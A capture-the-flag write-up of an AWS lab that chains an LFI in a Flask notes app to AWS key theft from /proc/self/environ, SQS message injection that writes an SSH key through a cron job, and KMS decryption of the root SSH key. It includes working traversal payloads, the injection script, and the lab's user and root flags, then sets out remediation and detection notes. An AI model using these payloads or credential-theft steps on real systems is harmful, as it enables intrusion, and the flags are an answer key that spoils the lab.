# Queued — Hack Smarter Labs (AWS)

**Difficulty:** Easy  
**Platform:** [Hack Smarter Labs](https://hack-smarter.com)  
**Category:** Web application → AWS cloud  
**Date:** December 2026

---

This lab is a realistic web-to-cloud pivot. A small company runs a Flask app called Nyan CMS on an EC2 instance. The app leaks a long-lived AWS credential through a file read. That credential can send messages to an SQS queue, which a cron job consumes without sanitising the filename. That cron job gives you SSH as `gregor`. `gregor` has a second AWS credential that can pull an encrypted file from S3 and decrypt it with KMS. The plaintext is the root SSH key.

The whole chain is six links, and it maps directly onto how real breaches happen: each single finding on its own is High severity; the chain is Critical.

**Flags**

- User: `6455efc98c9902567ebaccc61dc17124`
- Root: `f33109e01d99d64775459d1dd41d593e`

---

## Contents

1. [The AWS services you actually need](#the-aws-services-you-actually-need)
2. [Recon](#recon)
3. [Finding the LFI](#finding-the-lfi)
4. [Stealing the AWS keys](#stealing-the-aws-keys)
5. [Assuming the web identity](#assuming-the-web-identity)
6. [Discovery, including the tools that failed](#discovery-including-the-tools-that-failed)
7. [Reading the cron source](#reading-the-cron-source)
8. [SQS injection](#sqs-injection)
9. [SSH as gregor](#ssh-as-gregor)
10. [Lateral movement: gregor's AWS creds](#lateral-movement-gregors-aws-creds)
11. [S3 and KMS](#s3-and-kms)
12. [Root](#root)
13. [Findings](#findings)
14. [Detection notes](#detection-notes)
15. [Tools tried but not applicable](#tools-tried-but-not-applicable)
16. [What I learned](#what-i-learned)

---

## The AWS services you actually need

Five services, one sentence each.

**IAM** — the account's users, roles, and permissions. Every API call is made on behalf of some IAM principal. Users have long-lived access keys; roles have temporary credentials that EC2 instances can assume.

**STS** — the "who am I?" endpoint. `aws sts get-caller-identity` tells you which principal you are. Always run it first when you get new credentials.

**SQS** — a message queue. Applications push messages, workers consume them. Crucially: SQS does not delete a message when it is read. It hides it for a visibility timeout (30 seconds by default), then makes it visible again. If the consumer never explicitly deletes the message, it will be re-read forever.

**S3** — object storage. Buckets contain files. Access is controlled by IAM policies.

**KMS** — encryption as a service. The key material never leaves AWS. Whether you can decrypt a blob is purely a policy question — if you have `kms:Decrypt`, you can decrypt it, full stop.

That is the whole vocabulary. Everything below follows from those five services.

---

## Recon

```bash
$ export TARGET=<TARGET_IP>
$ nmap -p- --min-rate 1000 $TARGET
```

![nmap top 1000 fast scan](screenshots/nmap%20top%201000%20fast%20scan.png)

Two ports: 22 and 8080. Nothing else.

```bash
$ nmap -p 22,8080 -sV -sC $TARGET
```

![Nmap service scan](screenshots/Nmap%20Service%20Scan.png)

Werkzeug 3.0.1 running Flask. Current version, no useful CVEs. SSH is also current. So this box is a logic bug, not a CVE chain. The app is called "Nyan CMS" and it looks like a file manager — the classic source of path traversal.

Two facts worth noting:

1. Only 8080 is exposed for web. No 80, no 443.
2. SSH is open. So the goal is a shell on 22, reached via 8080.

---

## Finding the LFI

Visit `http://<TARGET>:8080`.

![HTTP 8080 webpage](screenshots/HTTP%208080%20Webpage.png)

It is a notepad. The list on the left is saved notes. Click one and you get:

```
http://<TARGET>:8080/editor?file=note1
```

That `?file=` is the attack surface. Test whether it validates paths:

```
http://<TARGET>:8080/editor?file=../../../../etc/passwd
```

![LFI showing /etc/passwd](screenshots/LFI%20showing%20passwd%20file.png)

Full contents of `/etc/passwd`. The parameter is passed to an `open()` call without any canonicalisation. Any file the `www-data` user can read, we can read.

Two users of interest in the output:

- `ubuntu` — default EC2 user, not useful
- `gregor` — non-default, has a login shell, will be our pivot

![Nyan editor with file read in URL](screenshots/Nyan%20Editor%20%26%20File%20Read%20in%20URL.png)

Before moving on, start a terminal logger so every command from here is captured:

```bash
$ cd ~/queued
$ script -a evidence/terminal-log.txt
```

This is non-negotiable on any engagement. You cannot reconstruct commands from memory three hours later.

---

## Stealing the AWS keys

Linux exposes each process's environment block as `/proc/<pid>/environ`. The running process's own environment is `/proc/self/environ`. If the web app was started with static AWS credentials in its environment, the LFI gets them:

```
http://<TARGET>:8080/editor?file=../../../../proc/self/environ
```

![LFI showing AWS env secrets](screenshots/LFI%20showing%20AWS%20env%20secrets.png)

Three lines matter:

```
AWS_ACCESS_KEY_ID=AKIA...
AWS_SECRET_ACCESS_KEY=...
AWS_DEFAULT_REGION=us-east-1
```

That is a long-lived IAM user's access key. By default, these do not expire. They only stop working if someone rotates them or the lab resets.

Save them to a file outside the repo, with restricted permissions:

```bash
$ mkdir -p ~/queued/notes
$ cat > ~/queued/notes/creds-web.txt <<EOF
AWS_ACCESS_KEY_ID=AKIA...
AWS_SECRET_ACCESS_KEY=...
AWS_DEFAULT_REGION=us-east-1
EOF
$ chmod 600 ~/queued/notes/creds-web.txt
```

![AWS secrets saved to local file](screenshots/AWS_Secrets%20saved%20to%20local%20file.png)

The reason to save them in a file rather than just copying them into the terminal is that you will use them multiple times across multiple profiles and multiple sessions. Notes lost to scrollback are worse than worthless.

---

## Assuming the web identity

```bash
$ aws configure --profile web
```

Enter the three values. Then verify — every single time, on every new credential:

```bash
$ aws sts get-caller-identity --profile web
{
    "UserId": "AIDA...",
    "Account": "461451174369",
    "Arn": "arn:aws:iam::461451174369:user/web"
}
```

![Configuring AWS web profile and verifying](screenshots/Configuring%20AWS%20web%20profile%20%26%20verifying.png)

The ARN tells you three things: the account ID (`461451174369`), the principal type (user, not role), and the name (`web`).

**User** not **role** matters. Users have permanent credentials; roles have temporary credentials. A leaked user key is a persistent foothold until rotated. That is a finding in itself, before you have discovered a single permission.

---

## Discovery, including the tools that failed

The question now is: what can `web` actually do?

This is where most writeups skip straight to the answer. I am going to be honest about the process, because the failures are the interesting part.

### Pacu

Pacu is the "Metasploit of AWS". Import the credential:

```
Pacu > set_keys --key-alias web
Pacu > whoami
```

Same identity, confirmed by Pacu.

Then `iam__enum_permissions`. This module tries to read the user's own IAM policies:

```
[iam__enum_permissions]   web...
[iam__enum_permissions]     List groups for user failed
[iam__enum_permissions]       FAILURE: MISSING REQUIRED AWS PERMISSIONS
[iam__enum_permissions]     List user policies failed
[iam__enum_permissions]       FAILURE: MISSING REQUIRED AWS PERMISSIONS
[iam__enum_permissions]     List attached user policies failed
[iam__enum_permissions]       FAILURE: MISSING REQUIRED AWS PERMISSIONS
```

`web` cannot read its own policies. That is a design choice by the lab author. **You cannot enumerate this credential's permissions. You have to probe for them.**

### CloudFox

`cloudfox aws --profile web all-checks` is the natural next step. It issues every non-intrusive API call across every service in every region — 1,058 calls in total.

![CloudFox web all-checks output](screenshots/Cloufox%20web%20all-checks.png)

826 of those calls returned `AccessDenied`. That is because `web` is scoped to one service and one resource. Running `all-checks` against a low-privilege credential wastes 10 minutes to find out what a single targeted query would find in two seconds.

**Lesson:** enumerate wide when you have no leads. Enumerate narrow when you do. You already have a lead from the earlier recon — the app sends "reports" somewhere — so wide enumeration is the wrong move here.

### Targeted discovery

Ask only what you need:

```bash
$ aws sqs list-queues --profile web
{
    "QueueUrls": [
        "https://sqs.us-east-1.amazonaws.com/461451174369/reports"
    ]
}
```

One queue. Named `reports`. That is the pivot.

### Tools that don't apply

Documented here for the same reason the failures above are documented: knowing which tool is the wrong tool is a skill.

- **Pacu `iam__privesc_scan`** — attempts 21 escalation methods. Every one requires IAM write permissions (`iam:CreatePolicyVersion`, `iam:PassRole`, `iam:AttachUserPolicy`, ...) that `web` does not hold. Every method returned `AccessDenied`. This module is for mid-privilege identities on real engagements, not for a low-privilege credential on a queue-injection lab.
- **pathrunner** — 81 modules, all IAM-to-IAM escalation paths (`iam:PassRole` plus service creation, `iam:CreatePolicyVersion`, `sts:AssumeRole`). The Queued lab is not an IAM escalation. No module applies.
- **PMapper** — installed via pipx, crashed on startup with `ImportError: cannot import name 'Mapping' from 'collections'`. PMapper targets Python ≤3.9; Kali ships Python 3.14. Workaround exists (`uv tool install --python 3.9.21`), but the negative finding was already confirmed by Pacu.
- **`aws_consoler`** — for generating a browser console login URL from access keys. `gregor` and `web` both lack `sts:GetFederationToken`. The instance has no IAM role. The AWS account root user has no permanent credentials on the box. There is no console path on this lab. See F-07.

Four tools tried, zero advances from any of them. The lab was solved by one targeted SQS query, one LFI file read, and one boto3 script. That is not a failure of the tools — it is a signal that the right tool was a much simpler one.

---

## Reading the cron source

We know there is a queue. We do not know what consumes it. Guesswork is expensive here — the message format determines whether injection succeeds, and a wrong guess fails silently.

We have an LFI. Read the source.

The cron script is in `/opt/report.sh`:

```
http://<TARGET>:8080/editor?file=../../../../opt/report.sh
```

![LFI reading report.sh](screenshots/LFI%20reading%20report_sh.png)

```bash
#!/bin/bash
# Expected message body: filename=report.txt, content=malicious activity

report=$(aws sqs receive-message \
    --queue-url 'https://sqs.us-east-1.amazonaws.com/461451174369/reports' \
    --region 'us-east-1' \
    --query 'Messages[0].Body' \
    --output text)

if [[ -n "$report" && "$report" != "None" ]]; then
    filename=$(echo "$report" | cut -d ',' -f 1 | cut -d '=' -f 2)
    content=$(echo "$report" | cut -d ',' -f 2- | cut -d '=' -f 2-)

    echo "$content" > "/home/gregor/reports/$filename"
fi
```

Four things matter and nothing else:

1. **The message format is plain text**, `filename=..., content=...`. The comment at the top spells it out. **Not JSON.** This is the trap that the reference writeups usually bury — they send JSON, it silently fails, and the reader assumes the exploit is broken.

2. **The base directory is `/home/gregor/reports/`.** Path traversal to `.ssh/authorized_keys` is exactly one level: `../.ssh/authorized_keys`.

3. **`$filename` is unvalidated.** No canonicalisation, no path check, no assertion that the resolved path stays inside `reports/`. This is arbitrary file write as `gregor`.

4. **The script never calls `DeleteMessage`.** Messages are read once, never deleted, and cycle through visible/invisible every 30 seconds forever. This is the failure mode that costs the most time on this lab: stale messages from an earlier attempt block newer ones.

---

## SQS injection

Now the exploit is mechanical:

1. Generate a fresh SSH keypair.
2. Send one message with body `filename=../.ssh/authorized_keys, content=<public key>`.
3. Wait for the cron to fire.
4. SSH in.

```bash
$ ssh-keygen -t ed25519 -f ~/.ssh/gregor_key -N ""
```

![Creating SSH keypair for gregor](screenshots/Creating%20SSH%20keypair%20for%20gregor.png)

The send is a small boto3 script, not a CLI one-liner. Three reasons: no shell quoting problems with the public key, reusable, and auditable. Here it is:

```python
import boto3

session = boto3.Session(profile_name="web")
sqs = session.client("sqs", region_name="us-east-1")

QUEUE_URL = "https://sqs.us-east-1.amazonaws.com/461451174369/reports"

with open("/home/kali/.ssh/gregor_key.pub") as f:
    PUBLIC_KEY = f.read().strip()

MESSAGE_BODY = f"filename=../.ssh/authorized_keys, content={PUBLIC_KEY}"

response = sqs.send_message(QueueUrl=QUEUE_URL, MessageBody=MESSAGE_BODY)
print("Message sent. MessageId:", response["MessageId"])
```

![send_message.py](screenshots/send_message%20python%20script.png)

Two details in the script matter more than they look:

- `boto3.Session(profile_name="web")` — the script loads the credential from `~/.aws/credentials`. No keys live in code. That is the correct pattern.
- `MESSAGE_BODY` is an **f-string**, not `json.dumps(...)`. JSON fails silently against `report.sh`'s `cut` parser. Read the source, match the format.

### The trap: purge first

Because `report.sh` never deletes messages, any message sent during an earlier failed attempt is still in the queue. SQS is roughly FIFO — the cron job will re-read the old message first, forever, and never get to the new one.

![Failed injection attempt - wrong message format](screenshots/Send%20gregor%20key%20via%20AWS%20SQS-%20Failed.png)

That screenshot is my first attempt. It failed because I sent JSON. The message went into the queue and stayed there, blocking every retry until I purged.

Purge first:

```bash
$ aws sqs purge-queue \
    --queue-url "https://sqs.us-east-1.amazonaws.com/461451174369/reports" \
    --profile web

$ aws sqs get-queue-attributes \
    --queue-url "https://sqs.us-east-1.amazonaws.com/461451174369/reports" \
    --attribute-names "ApproximateNumberOfMessages" "ApproximateNumberOfMessagesNotVisible" \
    --profile web
{
    "Attributes": {
        "ApproximateNumberOfMessages": "0",
        "ApproximateNumberOfMessagesNotVisible": "0"
    }
}
```

Both zero. Good. Now send.

```bash
$ python3 evidence/send_message.py
Message sent. MessageId: <uuid>
```

![Script execution](screenshots/scripts%20execution.png)

### Verification, done right

Wait 90 seconds. Then check:

```bash
$ aws sqs get-queue-attributes \
    --queue-url "https://sqs.us-east-1.amazonaws.com/461451174369/reports" \
    --attribute-names "ApproximateNumberOfMessages" "ApproximateNumberOfMessagesNotVisible" \
    --profile web
{
    "Attributes": {
        "ApproximateNumberOfMessages": "0",
        "ApproximateNumberOfMessagesNotVisible": "1"
    }
}
```

![Watching the queue](screenshots/Watching%20the%20queue.png)

`0 / 1` means one message is currently invisible — being processed. The cron job picked it up.

But queue counts are approximate. The **reliable** verification is to use the LFI to read what the cron actually wrote:

```
http://<TARGET>:8080/editor?file=../../../../home/gregor/.ssh/authorized_keys
```

If your public key is there, injection worked. If the file is empty after 3 minutes, the message format is wrong — go back and re-read `report.sh`.

In a real engagement, this is the difference between "we believe the file was written" and "we verified the file was written." Always verify.

---

## SSH as gregor

```bash
$ ssh -i ~/.ssh/gregor_key gregor@<TARGET>
The authenticity of host '...' can't be established.
ED25519 key fingerprint is SHA256:...
Are you sure you want to continue connecting? yes
gregor@ip-XX-XX-XX-XX:~$
```

![Shell as gregor](screenshots/Shell%20as%20gregor%20using%20private%20key.png)

That host-key prompt is expected on every first connection. Type `yes`.

User flag:

```bash
gregor@ip-XX-XX-XX-XX:~$ cat user.txt
6455efc98c9902567ebaccc61dc17124
```

---

## Lateral movement: gregor's AWS creds

`gregor` is an OS user, but he also has AWS credentials on disk. In real engagements, this is where an OS boundary becomes a cloud boundary — they are not the same thing.

```bash
gregor@ip-XX-XX-XX-XX:~$ cat ~/.aws/credentials
[default]
aws_access_key_id = AKIA...
aws_secret_access_key = ...
```

![gregor has AWS secrets](screenshots/Gregors%20shell%20has%20aws%20secrets.png)

Back on Kali:

```bash
$ aws configure --profile gregor
$ aws sts get-caller-identity --profile gregor
{
    "Arn": "arn:aws:iam::461451174369:user/gregor"
}
```

![AWS configure profile gregor](screenshots/AWS%20configure%20profile%20gregor.png)

Different IAM user. Same account. Different permissions.

---

## S3 and KMS

List buckets:

```bash
$ aws s3 ls --profile gregor
2024-09-12 15:43:21 backups-461451174369
```

One bucket. One object inside it:

```bash
$ aws s3 ls s3://backups-461451174369/ --profile gregor
2024-09-12 15:43:22       1560 access.enc
```

Download:

```bash
$ mkdir -p ~/queued/evidence
$ aws s3 cp s3://backups-461451174369/access.enc ~/queued/evidence/access.enc --profile gregor
```

![gregor S3 bucket backup download](screenshots/gregor%20S3%20bucket%20backup%20data%20download.png)

Inspect the envelope before decrypting:

```bash
$ jq 'keys' evidence/access.enc
["CiphertextBlob", "KeyId"]
$ jq -r '.KeyId' evidence/access.enc
arn:aws:kms:us-east-1:461451174369:key/<KEY_ID>
```

![Access encoded key structure](screenshots/Access%20endoded%20key.png)

That structure — `CiphertextBlob` plus `KeyId` — is the KMS envelope. To decrypt, we need `kms:Decrypt` on that key.

Extract the raw ciphertext and decrypt:

```bash
$ jq -r '.CiphertextBlob' evidence/access.enc | base64 -d > evidence/ciphertext.bin

$ aws kms decrypt \
    --ciphertext-blob fileb://evidence/ciphertext.bin \
    --query Plaintext \
    --output text \
    --profile gregor \
    | base64 -d > evidence/root_key

$ head -1 evidence/root_key
-----BEGIN OPENSSH PRIVATE KEY-----
```

![KMS decryption to get root SSH key](screenshots/AWS%20KMS%20decrryption%20to%20get%20SSH%20private%20key%20of%20root.png)

Two CLI details worth memorizing:

- `fileb://` (with the **b**) reads a file as binary. For text files, use `file://`. Get it wrong and KMS returns `InvalidCiphertextException`.
- `--query Plaintext --output text` returns the base64-encoded plaintext. Pipe through `base64 -d` to get the actual key bytes.

The KMS key itself was not stolen. The key material never leaves AWS. We just had a principal with permission to call `kms:Decrypt`. That is the lesson: KMS is a **policy** boundary, not a cryptographic one.

---

## Root

```bash
$ chmod 600 evidence/root_key
$ ssh -i evidence/root_key root@<TARGET>
root@ip-XX-XX-XX-XX:~# cat /root/root.txt
f33109e01d99d64775459d1dd41d593e
```

![Root shell and flag](screenshots/Root%20shell%20%26%20flag.png)

Full compromise.

---

## Findings

Ordered by attack-chain dependency, not severity alone — a reader following them in order reconstructs the exploit.

### F-01: LFI in `/editor?file=`

**Severity:** Critical (8.6)  
**Location:** `http://<target>:8080/editor?file=`  
Unauthenticated arbitrary file read. Any file the web process can access is readable by anyone.  
**Fix:** Static allow-list of filenames. Reject `..` and `/`. Canonicalise with `realpath` and assert the resolved path is inside the application base directory.

### F-02: AWS credentials in the web process environment

**Severity:** Critical (10.0)  
**Location:** `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY` in the web process's `/proc/self/environ`.  
Long-lived IAM user credentials, inherited by the process, reachable via any file-read primitive.  
**Fix:** Attach an EC2 instance profile (IAM role). Use IMDSv2 for short-lived credentials. Delete the `web` IAM user.

### F-03: `web` has `sqs:SendMessage` on `reports`

**Severity:** High (7.7)  
**Location:** IAM user `web` → `sqs:SendMessage` on `arn:aws:sqs:us-east-1:461451174369:reports`.  
The web identity can inject messages into a queue whose consumer trusts its input.  
**Fix:** Remove `sqs:SendMessage` from `web`. If required, restrict the queue ARN and add an SQS `Condition` on `aws:SourceArn`.

### F-04: Path traversal in `/opt/report.sh`

**Severity:** Critical (8.8)  
**Location:** `/opt/report.sh` — cron job, runs as `gregor`, every minute.  
Reads SQS messages and writes `content` to `/home/gregor/reports/<filename>` where `filename` is unvalidated.  
**Fix:** Canonicalise with `realpath`. Reject anything outside `/home/gregor/reports/`. Add `aws sqs delete-message` after successful processing.

### F-05: `gregor` has AWS credentials in `~/.aws/credentials`

**Severity:** High (8.0)  
**Location:** `/home/gregor/.aws/credentials`.  
Long-lived IAM user credentials, stored on the OS user's home directory. Any compromise of the OS account is a cloud-account compromise.  
**Fix:** Use IAM roles for EC2 workloads. OS users should never hold static AWS credentials.

### F-06: `gregor` can decrypt the root-key KMS envelope

**Severity:** Critical (9.9)  
**Location:** S3 `s3://backups-461451174369/access.enc` plus KMS key `arn:aws:kms:us-east-1:461451174369:key/<KEY_ID>`.  
`gregor` has both `s3:GetObject` on the bucket and `kms:Decrypt` on the key. The object contains the root SSH private key.  
**Fix:** KMS key policy should grant `kms:Decrypt` only to a break-glass role. Rotate the root key on any suspicion of compromise.

### F-07: No console-federation path from any compromised identity

**Severity:** Informational (negative finding)  
Three identity sources were checked for AWS console access via `sts:GetFederationToken`:

1. **`gregor`** — `aws_consoler` returned `AccessDenied`. Confirmed with `aws sts get-federation-token`.
2. **EC2 instance profile** — IMDSv2 `/latest/meta-data/iam/security-credentials/` returned HTTP 404. No role attached.
3. **AWS account root user** — no permanent credentials on the instance (correct posture).

Console pivot is not achievable. The credential chain terminates at CLI-level data exfiltration, which was sufficient for full compromise.

---

## Detection notes

**F-01 (LFI):** WAF rule matching `../` in any query parameter. Access-log regex `\?.*file=.*\.\.`. Trivial to detect — the LFI is not obfuscated.

**F-02 (env leak):** EDR scanning `/proc/*/environ` for `AWS_` prefixed variables. Cheaper: detect `sts:GetCallerIdentity` from a source IP outside the known application IP range.

**F-03 (SQS SendMessage):** CloudTrail `SendMessage` events from a principal that has never sent to that queue. Baseline per-queue senders.

**F-04 (cron path traversal):** Filebeat or Falco watching `/home/gregor/.ssh/authorized_keys` for content changes. Any modification to a user's SSH authorized keys outside documented rotation is high-signal.

**F-05 (creds on disk):** AWS GuardDuty has a finding type for "IAM user credentials used from an unusual location". Enable GuardDuty in every account.

**F-06 (KMS Decrypt):** CloudTrail `Decrypt` events. Baseline principals per key ARN. Review the key policy for any principal that is a *user* rather than a *role* — users with `kms:Decrypt` are almost always a red flag.

**F-07:** No detection needed. Absence of `sts:GetFederationToken` and instance profiles is what a hardened account should look like.

The pattern across the cloud-side detections: **baselining**. A defender who has not baselined which principals call which APIs cannot detect any of this.

---

## Tools tried but not applicable

Documented because a tool that does not apply is still a data point.

| Tool | Why not applicable |
|---|---|
| Pacu `iam__privesc_scan` | 21 escalation methods, all require IAM write permissions the `web` user does not have. Every attempt returned `AccessDenied`. |
| pathrunner | 81 modules, all IAM-to-IAM escalation paths. The lab is not an IAM escalation. No module applies. |
| PMapper | `ImportError: cannot import name 'Mapping' from 'collections'`. PMapper targets Python ≤3.9; Kali ships 3.14. Workaround via `uv --python 3.9` exists but Pacu had already confirmed the negative finding. |
| CloudFox `all-checks` | 1,058 calls, 826 `AccessDenied`. For a scoped credential, a single `aws sqs list-queues` is the right query. |
| aws_consoler | `gregor` lacks `sts:GetFederationToken`. Instance has no role. See F-07. |

Four tools, zero advances. That is not a failure of the tools — it is a signal about which tool was correct for this lab. The right tool was a 15-line boto3 script, one targeted SQS query, and one LFI read of a shell script.

---

## What I learned

1. **The process environment is a credential source.** Any file-read primitive on a cloud-hosted process is a credential-disclosure primitive. Mitigate with IAM roles, not environment variables.

2. **Read the consumer source.** Every failed attempt on this box came from guessing the SQS message format. The correct format was one LFI read away.

3. **SQS without `DeleteMessage` is a trap.** Stale messages block new ones indefinitely. Purge before each retry.

4. **Enumerate narrow when you have a lead.** 1,058 API calls returning 826 `AccessDenied` is noise. One `aws sqs list-queues` is signal.

5. **KMS is a policy surface.** Encryption at rest does not protect against a principal with `kms:Decrypt`.

6. **Knowing which tool is wrong is a skill.** Pacu `privesc_scan`, pathrunner, PMapper, and CloudFox `all-checks` all looked relevant. None of them advanced the chain. Documenting why is more valuable than pretending they worked.

7. **Least privilege is a chain property.** Each finding here is High on its own. The chain — LFI → credentials → SQS → cron → lateral → KMS → root — is Critical. That is how real breaches happen.

---

## References

- [Hack Smarter Labs](https://hack-smarter.com)
- [AWS IAM best practices](https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html)
- [KMS key policies](https://docs.aws.amazon.com/kms/latest/developerguide/key-policies.html)
- [CloudFox](https://github.com/BishopFox/cloudfox)
- [Pacu](https://github.com/RhinoSecurityLabs/pacu)
- [PMapper](https://github.com/nccgroup/PMapper)
- [aws_consoler](https://github.com/NetSPI/aws_consoler)
- [pathrunner](https://github.com/DataDog/pathrunner)
